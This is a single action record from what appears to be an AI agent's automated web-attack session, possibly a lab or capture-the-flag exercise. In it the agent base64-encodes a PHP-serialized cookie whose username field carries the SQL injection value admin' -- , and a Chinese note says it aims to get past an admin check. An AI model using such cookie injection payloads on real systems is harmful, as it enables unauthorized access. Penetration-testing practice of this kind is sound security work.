# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~1s, base64 encode serialized payload with SQL injection in cookie username for DB re-query bypass","directly_call_identifier":"encode_sqli_in_cookie_username","directly_call_tool_name":"encode","directly_call_tool_params":{"text":"a:2:{s:8:\"username\";s:10:\"admin' -- \";s:8:\"password\";s:4:\"test\";}","type":"base64"},"next_movements":[{"content":"尝试在cookie值中注入SQL注释绕过admin检查的DB重查逻辑","id":"try_sqli_in_cookie_value","op":"add"}]}
```

